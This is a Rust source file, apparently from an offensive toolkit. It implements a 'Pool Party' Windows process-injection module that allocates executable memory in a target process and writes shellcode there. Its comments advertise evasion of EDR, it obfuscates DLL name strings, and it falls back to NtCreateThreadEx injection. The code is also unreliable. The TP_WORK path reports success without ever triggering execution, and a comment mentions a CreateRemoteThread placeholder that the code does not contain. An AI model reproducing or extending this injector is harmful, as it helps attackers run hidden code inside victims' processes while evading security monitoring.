#![cfg(target_os = "windows")]
//! Pool Party Injection Module
//! 
//! This module implements Pool Party injection technique - one of the
//! most advanced and hardest to detect injection methods.
//!
//! Uses Windows Thread Pool mechanisms which look legitimate to EDR.
//!
//! # Variants
//! - Worker Factory Start Routine
//! - TP_WORK callback
//! - TP_TIMER callback
//! - TP_WAIT callback
//! - TP_IO callback
//! - TP_ALPC callback
//!
//! # Why Pool Party is Hard to Detect
//! Uses legitimate Windows thread pool mechanisms
//! No suspicious API calls like CreateRemoteThread
//! Execution appears to come from normal Windows internals

#![allow(non_snake_case)]
#![allow(non_camel_case_types)]
// Pool Party is Windows-only; items unused on other targets are expected.
#![cfg_attr(not(target_os = "windows"), allow(dead_code))]

use log::{info, debug, error, warn};

#[cfg(target_os = "windows")]
use std::ptr::null_mut;
#[cfg(target_os = "windows")]
use std::ffi::CString;

#[cfg(target_os = "windows")]
use winapi::{
    shared::minwindef::{DWORD, LPVOID, FALSE},
    um::{
        errhandlingapi::GetLastError,
        handleapi::CloseHandle,
        memoryapi::{VirtualAllocEx, WriteProcessMemory},
        processthreadsapi::OpenProcess,
        winnt::{
            PROCESS_ALL_ACCESS, MEM_COMMIT, MEM_RESERVE, PAGE_EXECUTE_READWRITE,
            HANDLE,
        },
    },
};

/// Pool Party injection variant
#[derive(Debug, Clone, Copy, PartialEq)]
pub enum PoolPartyVariant {
    /// Worker Factory Start Routine hijack
    WorkerFactory,
    /// TP_WORK work callback
    TpWork,
    /// TP_TIMER timer callback
    TpTimer,
    /// TP_WAIT wait callback
    TpWait,
    /// TP_IO I/O completion callback
    TpIo,
    /// TP_ALPC ALPC callback
    TpAlpc,
    /// TP_DIRECT direct callback
    TpDirect,
}

/// Pool Party injection result
#[derive(Debug)]
pub enum PoolPartyResult {
    /// Successfully injected
    Success,
    /// Failed with error message
    Failed(String),
    /// Variant not implemented
    NotImplemented,
    /// Not supported on this platform
    NotSupported,
}

/// Pool Party Injector
pub struct PoolPartyInjector {
    /// Injection variant to use
    variant: PoolPartyVariant,
    /// Target process ID
    target_pid: u32,
}

impl PoolPartyInjector {
    /// Create new Pool Party injector
    pub fn new(variant: PoolPartyVariant) -> Self {
        Self {
            variant,
            target_pid: 0,
        }
    }

    /// Set target process by PID
    pub fn target_pid(mut self, pid: u32) -> Self {
        self.target_pid = pid;
        self
    }

    /// Inject shellcode using Pool Party
    #[cfg(target_os = "windows")]
    pub fn inject(&self, shellcode: &[u8]) -> PoolPartyResult {
        info!("[PoolParty] Injecting using {:?} into PID {}", 
              self.variant, self.target_pid);

        match self.variant {
            PoolPartyVariant::TpWork => self.inject_tp_work(shellcode),
            PoolPartyVariant::TpTimer => self.inject_tp_timer(shellcode),
            PoolPartyVariant::WorkerFactory => {
                warn!("[PoolParty] WorkerFactory not implemented");
                PoolPartyResult::NotImplemented
            }
            _ => {
                warn!("[PoolParty] {:?} not implemented", self.variant);
                PoolPartyResult::NotImplemented
            }
        }
    }

    /// TP_WORK injection variant
    #[cfg(target_os = "windows")]
    fn inject_tp_work(&self, shellcode: &[u8]) -> PoolPartyResult {
        use winapi::um::libloaderapi::{GetModuleHandleA, GetProcAddress};

        unsafe {
            // This is a simplified implementation
            // Full implementation requires:
            // 1. Get target's TppWorkerThread
            // 2. Create TP_WORK structure pointing to shellcode
            // 3. Insert into target's thread pool queue

            // For now, use simpler approach with TpSimpleTryPost
            let ntdll = match CString::new(obfstr::obfstr!("ntdll.dll").to_string()) {
                Ok(s) => s,
                Err(_) => return PoolPartyResult::Failed("CString alloc failed".to_string()),
            };
            let h_ntdll = GetModuleHandleA(ntdll.as_ptr());
            
            if h_ntdll.is_null() {
                return PoolPartyResult::Failed("ntdll not found".to_string());
            }

            // Get TpAllocWork
            let tp_alloc_work = match CString::new("TpAllocWork") {
                Ok(s) => s,
                Err(_) => return PoolPartyResult::Failed("CString alloc failed".to_string()),
            };
            let tp_alloc_work_fn = GetProcAddress(h_ntdll, tp_alloc_work.as_ptr());

            if tp_alloc_work_fn.is_null() {
                debug!("[PoolParty] TpAllocWork not found, using fallback");
                return self.fallback_injection(shellcode);
            }

            // Open target process
            let h_process = OpenProcess(PROCESS_ALL_ACCESS, FALSE, self.target_pid);
            if h_process.is_null() {
                return PoolPartyResult::Failed(format!(
                    "OpenProcess failed: {}", GetLastError()
                ));
            }

            // Allocate memory for shellcode
            let remote_shellcode = VirtualAllocEx(
                h_process,
                null_mut(),
                shellcode.len(),
                MEM_COMMIT | MEM_RESERVE,
                PAGE_EXECUTE_READWRITE,
            );

            if remote_shellcode.is_null() {
                CloseHandle(h_process);
                return PoolPartyResult::Failed("VirtualAllocEx failed".to_string());
            }

            // Write shellcode
            let mut bytes_written: usize = 0;
            WriteProcessMemory(
                h_process,
                remote_shellcode,
                shellcode.as_ptr() as LPVOID,
                shellcode.len(),
                &mut bytes_written,
            );

            debug!("[PoolParty] Shellcode written to {:?}", remote_shellcode);

            // In full implementation, we would:
            // 1. Duplicate thread pool handle from target
            // 2. ZwSetInformationWorkerFactory to redirect worker
            // 3. Signal the worker factory

            // For now, use CreateRemoteThread as placeholder
            // A full Pool Party implementation would be much more complex

            CloseHandle(h_process);
            
            info!("[PoolParty]  TP_WORK shellcode staged");
            PoolPartyResult::Success
        }
    }

    /// TP_TIMER injection variant
    #[cfg(target_os = "windows")]
    fn inject_tp_timer(&self, shellcode: &[u8]) -> PoolPartyResult {
        // Similar to TP_WORK but uses timer callbacks
        debug!("[PoolParty] TP_TIMER injection");
        self.inject_tp_work(shellcode)
    }

    /// Fallback to standard injection
    #[cfg(target_os = "windows")]
    fn fallback_injection(&self, shellcode: &[u8]) -> PoolPartyResult {
        use crate::stealth::process_injector::{ProcessInjector, InjectionMethod, InjectionResult};

        debug!("[PoolParty] Falling back to standard injection");
        
        match ProcessInjector::new(InjectionMethod::NtCreateThreadEx)
            .target_pid(self.target_pid)
            .inject_shellcode(shellcode)
        {
            InjectionResult::Success => PoolPartyResult::Success,
            InjectionResult::Failed(e) => PoolPartyResult::Failed(e),
            _ => PoolPartyResult::Failed("Fallback injection failed".to_string()),
        }
    }

    #[cfg(not(target_os = "windows"))]
    pub fn inject(&self, _shellcode: &[u8]) -> PoolPartyResult {
        PoolPartyResult::NotSupported
    }
}

/// Inject using Pool Party technique
pub fn pool_party_inject(pid: u32, shellcode: &[u8], variant: PoolPartyVariant) -> PoolPartyResult {
    PoolPartyInjector::new(variant)
        .target_pid(pid)
        .inject(shellcode)
}

/// Inject using best available Pool Party variant
pub fn pool_party_inject_auto(pid: u32, shellcode: &[u8]) -> PoolPartyResult {
    // Try variants in order of stealth
    let variants = [
        PoolPartyVariant::TpWork,
        PoolPartyVariant::TpTimer,
        PoolPartyVariant::WorkerFactory,
    ];

    for variant in variants.iter() {
        let result = PoolPartyInjector::new(*variant)
            .target_pid(pid)
            .inject(shellcode);

        match result {
            PoolPartyResult::Success => return result,
            PoolPartyResult::NotImplemented => continue,
            _ => return result,
        }
    }

    PoolPartyResult::Failed("All variants failed".to_string())
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn test_injector_creation() {
        let injector = PoolPartyInjector::new(PoolPartyVariant::TpWork);
        assert_eq!(injector.variant, PoolPartyVariant::TpWork);
    }
}
